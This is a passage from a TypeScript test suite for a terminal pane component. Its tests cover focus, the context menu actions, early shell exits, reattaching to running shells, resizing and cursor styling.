      const view = render(<TerminalPane projectId="project-1" visible active={false} />);
      const terminal = mocks.terminals[0];
      await waitFor(() => expect(screen.queryByTestId("dock-terminal-loading-inactive")).toBeNull());
      expect(terminal.focus).not.toHaveBeenCalled();

      view.rerender(<TerminalPane projectId="project-1" visible active />);

      expect(terminal.focus).toHaveBeenCalled();
    });

    it("activates itself on a press before the terminal sees it", () => {
      const onActivate = vi.fn();
      render(<TerminalPane projectId="project-1" visible active={false} onActivate={onActivate} />);

      fireEvent.pointerDown(screen.getByTestId("dock-terminal-host-inactive"));

      expect(onActivate).toHaveBeenCalledOnce();
    });

    it("names the pane and xterm's input after the terminal", () => {
      const view = render(<TerminalPane projectId="project-1" tabId="tab-1" title={BUILD} visible />);
      const pane = screen.getByRole("group", { name: "Build" });
      expect(pane).toHaveAttribute("id", "terminal-pane-tab-1");
      const input = (mocks.terminals[0] as unknown as { textarea: HTMLTextAreaElement }).textarea;
      expect(input.getAttribute("aria-label")).toBe("Build");

      view.rerender(<TerminalPane projectId="project-1" tabId="tab-1" title={SERVER} visible />);
      expect(input.getAttribute("aria-label")).toBe("Server");
    });

    it("lists the viewport actions and greys out Add to chat and Copy without a selection", () => {
      render(<TerminalPane projectId="project-1" tabId="tab-1" title={BUILD} visible />);

      fireEvent.contextMenu(screen.getByTestId("dock-terminal-host"));

      const menu = screen.getByTestId("dock-terminal-viewport-menu");
      const names = within(menu)
        .getAllByRole("menuitem")
        .map((item) => item.textContent?.trim());
      expect(names[0]).toBe(enWorkspace.terminal.menu.addToChat);
      expect(within(menu).getByRole("menuitem", { name: enWorkspace.terminal.menu.addToChat })).toHaveAttribute(
        "aria-disabled",
        "true",
      );
      expect(within(menu).getByRole("menuitem", { name: "Copy" })).toHaveAttribute("aria-disabled", "true");
      for (const name of ["Paste", "Select all", enWorkspace.terminal.find.label, "Clear", "Scroll to bottom"]) {
        expect(within(menu).getByRole("menuitem", { name })).not.toHaveAttribute("aria-disabled");
      }
      expect(within(menu).getByRole("menuitem", { name: "Copy" })).toHaveAttribute("aria-keyshortcuts", "Control+Shift+C");
    });

    it("adds the selection to the assistant as one terminal excerpt and clears it", () => {
      render(<TerminalPane projectId="project-1" tabId="tab-1" title={BUILD} programTitle="make" visible />);
      const terminal = mocks.terminals[0];
      terminal.getSelection.mockReturnValue("\r\n$ make\r\nerror: missing file\r\n");

      fireEvent.contextMenu(screen.getByTestId("dock-terminal-host"));
      fireEvent.click(screen.getByRole("menuitem", { name: enWorkspace.terminal.menu.addToChat }));

      expect(mocks.handoff).toHaveBeenCalledExactlyOnceWith("", {
        context: [expect.objectContaining({ kind: "terminal", label: "Build, 2 lines" })],
      });
      expect(terminal.clearSelection).toHaveBeenCalled();
    });

    it("leaves a selection alone when output changed it while the menu was open", () => {
      render(<TerminalPane projectId="project-1" tabId="tab-1" title={BUILD} visible />);
      const terminal = mocks.terminals[0];
      terminal.getSelection.mockReturnValue("first");
      fireEvent.contextMenu(screen.getByTestId("dock-terminal-host"));
      terminal.getSelection.mockReturnValue("second");

      fireEvent.click(screen.getByRole("menuitem", { name: enWorkspace.terminal.menu.addToChat }));

      expect(mocks.handoff).not.toHaveBeenCalled();
    });

    it("copies, pastes, selects all, clears and scrolls to the latest output from the menu", async () => {
      render(<TerminalPane projectId="project-1" visible />);
      const terminal = mocks.terminals[0] as (typeof mocks.terminals)[number] & {
        selectAll: ReturnType<typeof vi.fn>;
        scrollToBottom: ReturnType<typeof vi.fn>;
      };
      const host = screen.getByTestId("dock-terminal-host");
      const pick = (name: string) => {
        fireEvent.contextMenu(host);
        fireEvent.click(screen.getByRole("menuitem", { name }));
      };
      terminal.getSelection.mockReturnValue("ls -la");
      mocks.readClipboard.mockResolvedValue("echo \u001b[31mhi");

      pick("Copy");
      expect(mocks.clipboard).toHaveBeenCalledWith("ls -la");
      pick("Paste");
      await waitFor(() => expect(terminal.paste).toHaveBeenCalledWith("echo [31mhi"));
      pick("Select all");
      expect(terminal.selectAll).toHaveBeenCalled();
      pick("Clear");
      expect(terminal.clear).toHaveBeenCalled();
      pick("Scroll to bottom");
      expect(terminal.scrollToBottom).toHaveBeenCalled();
    });

    it("opens the find bar from the menu and leaves focus in its field", async () => {
      render(<TerminalPane projectId="project-1" visible />);
      await waitForSession();

      fireEvent.contextMenu(screen.getByTestId("dock-terminal-host"));
      fireEvent.click(screen.getByRole("menuitem", { name: enWorkspace.terminal.find.label }));

      expect(await screen.findByRole("textbox", { name: enWorkspace.terminal.find.label })).toBeInTheDocument();
      expect(mocks.searchAddons).toHaveLength(1);
    });

    it("keeps a shell that stopped right after it started, with Restart and Close", async () => {
      const onExit = vi.fn();
      const onRestart = vi.fn();
      render(<TerminalPane projectId="project-1" visible onExit={onExit} onRestart={onRestart} />);
      const terminal = mocks.terminals[0];
      await waitForSession();

      act(() => mocks.channels[0].onmessage?.({ event: "exit" }));

      expect(onExit).not.toHaveBeenCalled();
      expect(terminal.dispose).not.toHaveBeenCalled();
      expect(terminal.writeln).toHaveBeenCalledWith(`\r\n${enWorkspace.terminal.earlyExit}`, expect.any(Function));
      const bar = screen.getByTestId("dock-terminal-early-exit");
      expect(within(bar).getByRole("alert")).toHaveTextContent(enWorkspace.terminal.earlyExit);
      fireEvent.click(within(bar).getByRole("button", { name: enWorkspace.terminal.restart }));
      expect(onRestart).toHaveBeenCalledOnce();
      fireEvent.click(within(bar).getByRole("button", { name: "Close" }));
      expect(onExit).toHaveBeenCalledOnce();
    });

    it("closes right away when the user's own input stopped the shell, however soon", async () => {
      const onExit = vi.fn();
      render(<TerminalPane projectId="project-1" visible onExit={onExit} />);
      const terminal = mocks.terminals[0];
      await waitForSession();

      act(() => terminal.keyListener?.());
      act(() => mocks.channels[0].onmessage?.({ event: "exit" }));

      expect(onExit).toHaveBeenCalledOnce();
      expect(screen.queryByTestId("dock-terminal-early-exit")).toBeNull();
      expect(terminal.writeln).not.toHaveBeenCalledWith(`\r\n${enWorkspace.terminal.earlyExit}`, expect.any(Function));
    });

    it("counts a paste from the menu as the user's input", async () => {
      const onExit = vi.fn();
      mocks.readClipboard.mockResolvedValue("exit\r");
      render(<TerminalPane projectId="project-1" visible onExit={onExit} />);
      const terminal = mocks.terminals[0];
      await waitForSession();

      fireEvent.contextMenu(screen.getByTestId("dock-terminal-host"));
      fireEvent.click(screen.getByRole("menuitem", { name: "Paste" }));
      await waitFor(() => expect(terminal.paste).toHaveBeenCalledWith("exit\r"));
      act(() => mocks.channels[0].onmessage?.({ event: "exit" }));

      expect(onExit).toHaveBeenCalledOnce();
    });

    it("starts the early window when a pane that started in the background is first shown", async () => {
      const clock = clockAt(1_000_000);
      const onExit = vi.fn();
      const view = render(<TerminalPane projectId="project-1" visible={false} onExit={onExit} />);
      await waitForSession();

      clock.now += 60_000;
      view.rerender(<TerminalPane projectId="project-1" visible onExit={onExit} />);
      clock.now += EARLY_EXIT_MS - 1;
      act(() => mocks.channels[0].onmessage?.({ event: "exit" }));

      expect(onExit).not.toHaveBeenCalled();
      expect(screen.getByTestId("dock-terminal-early-exit")).toBeInTheDocument();
    });

    it("closes a background shell that stops long after it started, before it was shown", async () => {
      const clock = clockAt(1_000_000);
      const onExit = vi.fn();
      render(<TerminalPane projectId="project-1" visible={false} onExit={onExit} />);
      await waitForSession();

      clock.now += EARLY_EXIT_MS;
      act(() => mocks.channels[0].onmessage?.({ event: "exit" }));

      expect(onExit).toHaveBeenCalledOnce();
    });

    it("becomes the active pane when focus moves into it", () => {
      const onActivate = vi.fn();
      render(<TerminalPane projectId="project-1" visible active={false} onActivate={onActivate} />);
      const input = document.createElement("textarea");
      screen.getByTestId("dock-terminal-host-inactive").append(input);

      act(() => input.focus());

      expect(onActivate).toHaveBeenCalledOnce();
    });

    it("leaves focus in its find field when a press there makes the pane active", async () => {
      const view = render(<TerminalPane projectId="project-1" visible active={false} />);
      await waitFor(() => expect(screen.queryByTestId("dock-terminal-loading-inactive")).toBeNull());
      const terminal = mocks.terminals[0];
      act(() => {
        terminal.keyHandler?.(new KeyboardEvent("keydown", { key: "F", ctrlKey: true, shiftKey: true, cancelable: true }));
      });
      const field = await screen.findByLabelText(enWorkspace.terminal.find.label);
      act(() => field.focus());
      terminal.focus.mockClear();

      view.rerender(<TerminalPane projectId="project-1" visible active />);

      expect(terminal.focus).not.toHaveBeenCalled();
      expect(field).toHaveFocus();
    });

    it("repaints an open terminal in the new accent and preset colors", async () => {
      mocks.settings.terminalColorTheme = "system";
      const tokens: Record<string, string> = { "--background": "#101010", "--primary": "#3366ff" };
      const realGetComputedStyle = globalThis.getComputedStyle;
      vi.stubGlobal("getComputedStyle", () => ({ getPropertyValue: (name: string) => tokens[name] ?? "" }));
      try {
        document.documentElement.setAttribute("style", "--accent-probe: 1");
        render(<TerminalPane projectId="project-1" visible />);
        const terminal = mocks.terminals[0];
        await waitForSession();
        expect(terminal.options.theme).toMatchObject({ background: "#101010", cursor: "#3366ff" });

        tokens["--background"] = "#202020";
        tokens["--primary"] = "#ff6633";
        act(() => document.documentElement.setAttribute("style", "--accent-probe: 2"));

        await waitFor(() => expect(terminal.options.theme).toMatchObject({ background: "#202020", cursor: "#ff6633" }));
        expect(screen.getByTestId("dock-terminal").style.backgroundColor).toBe("rgb(32, 32, 32)");
      } finally {
        document.documentElement.removeAttribute("style");
        vi.stubGlobal("getComputedStyle", realGetComputedStyle);
      }
    });

    it("sends the pty size once a drag settles, or at once when the pointer is released", async () => {
      vi.useFakeTimers();
      render(<TerminalPane projectId="project-1" visible />);
      await act(async () => {
        await vi.advanceTimersByTimeAsync(0);
      });
      const terminal = mocks.terminals[0];
      const resizes = () => mocks.invoke.mock.calls.filter(([command]) => command === "term_resize");
      const observe = (cols: number) => {
        terminal.cols = cols;
        act(() => mocks.resizeObservers[0].callback([], {} as ResizeObserver));
      };
      const advance = async (ms: number) => {
        await act(async () => {
          await vi.advanceTimersByTimeAsync(ms);
        });
      };
      await advance(RESIZE_SETTLE_MS);
      const before = resizes().length;

      observe(100);
      await advance(RESIZE_SETTLE_MS - 1);
      observe(110);
      await advance(RESIZE_SETTLE_MS - 1);
      expect(resizes()).toHaveLength(before);
      expect(mocks.fitAddons[0].fit).toHaveBeenCalled();
      await advance(1);
      expect(resizes()).toHaveLength(before + 1);
      expect(resizes().at(-1)?.[1]).toMatchObject({ cols: 110 });

      observe(120);
      act(() => {
        window.dispatchEvent(new Event("pointerup"));
      });
      await advance(0);
      expect(resizes()).toHaveLength(before + 2);
      expect(resizes().at(-1)?.[1]).toMatchObject({ cols: 120 });
      await advance(RESIZE_SETTLE_MS);
      expect(resizes()).toHaveLength(before + 2);
    });

    it("asks for a modifier on a link while a program reads the mouse", async () => {
      render(<TerminalPane projectId="project-1" visible />);
      (mocks.terminals[0] as unknown as { modes: { mouseTrackingMode: string } }).modes.mouseTrackingMode = "vt200";

      act(() => mocks.linkTooltip?.hover({ label: "main.tex", kind: "file" }, new MouseEvent("mousemove")));

      expect(await screen.findByRole("tooltip")).toHaveTextContent(/(⌘|Ctrl)-click to open$/);
    });
  });

  describe("shells that outlive the pane", () => {
    const ADOPTED = {
      id: "term-9",
      slot: 2,
      shell: "posix",
      shellId: "auto",
      shellName: "zsh",
      root: "/work/project",
      cols: 120,
      rows: 30,
      busy: true,
      program: "vim",
      attached: false,
    };

    it("attaches to an adopted shell, replays its history and drops replies until the replay is parsed", async () => {
      mocks.invoke.mockImplementation((command: string) =>
        Promise.resolve(command === "term_attach" ? ADOPTED : undefined),
      );
      const onActivity = vi.fn();
      const view = render(
        <TerminalPane projectId="project-1" tabId="tab-9" sessionId="term-9" visible onActivity={onActivity} />,
      );
      const terminal = mocks.terminals[0];
      let finishReplay: (() => void) | undefined;
      terminal.write.mockImplementation((_data: string, done?: () => void) => {
        finishReplay = done;
      });
      await waitFor(() =>
        expect(mocks.invoke).toHaveBeenCalledWith(
          "term_attach",
          expect.objectContaining({ projectId: "project-1", id: "term-9", cols: 80, rows: 24 }),
        ),
      );
      act(() => mocks.channels[0].onmessage?.({ event: "snapshot", data: "old output", bytes: 10 }));
      expect(terminal.reset).toHaveBeenCalledTimes(1);
      expect(terminal.write).toHaveBeenCalledWith("old output", expect.any(Function));
      await waitFor(() => expect(onActivity).toHaveBeenCalledWith(true, "vim"));
      expect(terminalSessionFor("tab-9")).toEqual({ projectId: "project-1", sessionId: "term-9" });

      act(() => terminal.dataHandler?.("\x1b[?1;2c"));
      expect(writes()).toEqual([]);
      act(() => finishReplay?.());
      act(() => terminal.dataHandler?.("ls\r"));
      await waitFor(() => expect(writes()).toEqual(["ls\r"]));
      expect(mocks.invoke).not.toHaveBeenCalledWith("term_open", expect.anything());

      view.unmount();
      await waitFor(() =>
        expect(mocks.invoke).toHaveBeenCalledWith(
          "term_detach",
          expect.objectContaining({ id: "term-9", projectId: "project-1" }),
        ),
      );
      expect(mocks.invoke).not.toHaveBeenCalledWith("term_kill", expect.anything());
    });

    it("attaches a hidden pane without resizing the shell", async () => {
      mocks.invoke.mockImplementation((command: string) =>
        Promise.resolve(command === "term_attach" ? ADOPTED : undefined),
      );
      render(<TerminalPane projectId="project-1" sessionId="term-9" visible={false} autoStart />);
      await waitFor(() =>
        expect(mocks.invoke).toHaveBeenCalledWith(
          "term_attach",
          expect.objectContaining({ id: "term-9", cols: 0, rows: 0 }),
        ),
      );
    });

    it("opens a new shell when the adopted one is gone", async () => {
      mocks.invoke.mockImplementation((command: string) => {
        if (command === "term_attach") return Promise.reject(new Error("terminal session is not open"));
        return Promise.resolve(command === "term_open" ? OPENED : undefined);
      });
      render(<TerminalPane projectId="project-1" sessionId="term-gone" slot={3} visible />);
      await waitFor(() =>
        expect(mocks.invoke).toHaveBeenCalledWith(
          "term_open",
          expect.objectContaining({ options: expect.objectContaining({ slot: 3 }) }),
        ),
      );
    });

    it("passes the program a shell runs on to the dock", async () => {
      const onActivity = vi.fn();
      render(<TerminalPane projectId="project-1" visible onActivity={onActivity} />);
      await waitForSession();
      act(() => mocks.channels[0].onmessage?.({ event: "activity", busy: true, program: "npm" }));
      act(() => mocks.channels[0].onmessage?.({ event: "activity", busy: false, program: null }));
      expect(onActivity.mock.calls).toEqual([
        [true, "npm"],
        [false, null],
      ]);
    });

    it("never shows the early exit bar for an adopted shell and passes the exit status on", async () => {
      mocks.invoke.mockImplementation((command: string) =>
        Promise.resolve(command === "term_attach" ? ADOPTED : undefined),
      );
      const onExit = vi.fn();
      render(<TerminalPane projectId="project-1" sessionId="term-9" visible onExit={onExit} />);
      await waitFor(() => expect(mocks.invoke).toHaveBeenCalledWith("term_attach", expect.anything()));
      await act(async () => {});
      act(() => mocks.channels[0].onmessage?.({ event: "exit", code: 0, signal: null }));
      expect(screen.queryByTestId("dock-terminal-early-exit")).toBeNull();
      expect(onExit).toHaveBeenCalledWith({ code: 0, signal: null });
    });

    it.each([
      ["before the shell answers", true, { code: 0, signal: null }, "Build exited"],
      ["after the shell answers", false, { code: 2, signal: null }, "Build exited with code 2"],
    ])("keeps the last output of a shell that ended out of sight, with the exit %s", async (_when, first, exit, notice) => {
      let answer: (session: unknown) => void = () => {};
      mocks.invoke.mockImplementation((command: string) =>
        command === "term_attach" ? new Promise((resolve) => (answer = resolve)) : Promise.resolve(undefined),
      );
      const onExit = vi.fn();
      const title = "Build";
      render(<TerminalPane projectId="project-1" title={title} sessionId="term-9" visible onExit={onExit} />);
      await waitFor(() => expect(mocks.invoke).toHaveBeenCalledWith("term_attach", expect.anything()));
      const ended = () =>
        act(() => {
          mocks.channels[0].onmessage?.({ event: "snapshot", data: "built in 3s", bytes: 11 });
          mocks.channels[0].onmessage?.({ event: "exit", ...exit });
        });
      if (first) ended();
      await act(async () => answer({ ...ADOPTED, busy: false, program: null, exited: true }));
      if (!first) ended();
      expect(mocks.terminals[0].write).toHaveBeenCalledWith("built in 3s", expect.any(Function));
      expect(onExit).not.toHaveBeenCalled();
      expect(screen.getByTestId("dock-terminal-early-exit").textContent).toContain(notice);
      expect(screen.getByTestId("dock-terminal-early-exit").textContent).not.toContain("right after it started");
    });

    it("keeps a launched command's tab when it fails and says how", async () => {
      afterStartWindow();
      const onExit = vi.fn();
      const title = "Sign in";
      render(
        <TerminalPane
          projectId="project-1"
          title={title}
          visible
          launch={{ command: "claude", args: ["login"] }}
          onExit={onExit}
        />,
      );
      await waitForSession();
      act(() => mocks.channels[0].onmessage?.({ event: "exit", code: 1, signal: null }));
      expect(onExit).not.toHaveBeenCalled();
      expect(screen.getByTestId("dock-terminal-early-exit")).toHaveTextContent("Sign in exited with code 1");
    });
  });

  describe("text and cursor", () => {
    it("draws denser rows and an underline cursor when unfocused", () => {
      render(<TerminalPane projectId="project-1" visible />);
      expect(mocks.terminals[0].options).toMatchObject({
        lineHeight: TERMINAL_LINE_HEIGHT,
        cursorInactiveStyle: "underline",
        cursorBlink: true,
      });
      expect(screen.getByTestId("dock-terminal")).toHaveClass("p-1");
    });

    it("stops the cursor blinking while the system asks for less motion", () => {
      mocks.reducedMotion = true;
      const view = render(<TerminalPane projectId="project-1" visible />);
      const terminal = mocks.terminals[0];
      expect(terminal.options.cursorBlink).toBe(false);

      mocks.reducedMotion = false;
      view.rerender(<TerminalPane projectId="project-1" visible />);
      expect(terminal.options.cursorBlink).toBe(true);

      mocks.reducedMotion = true;
      view.rerender(<TerminalPane projectId="project-1" visible />);
      expect(terminal.options.cursorBlink).toBe(false);
    });
  });
});
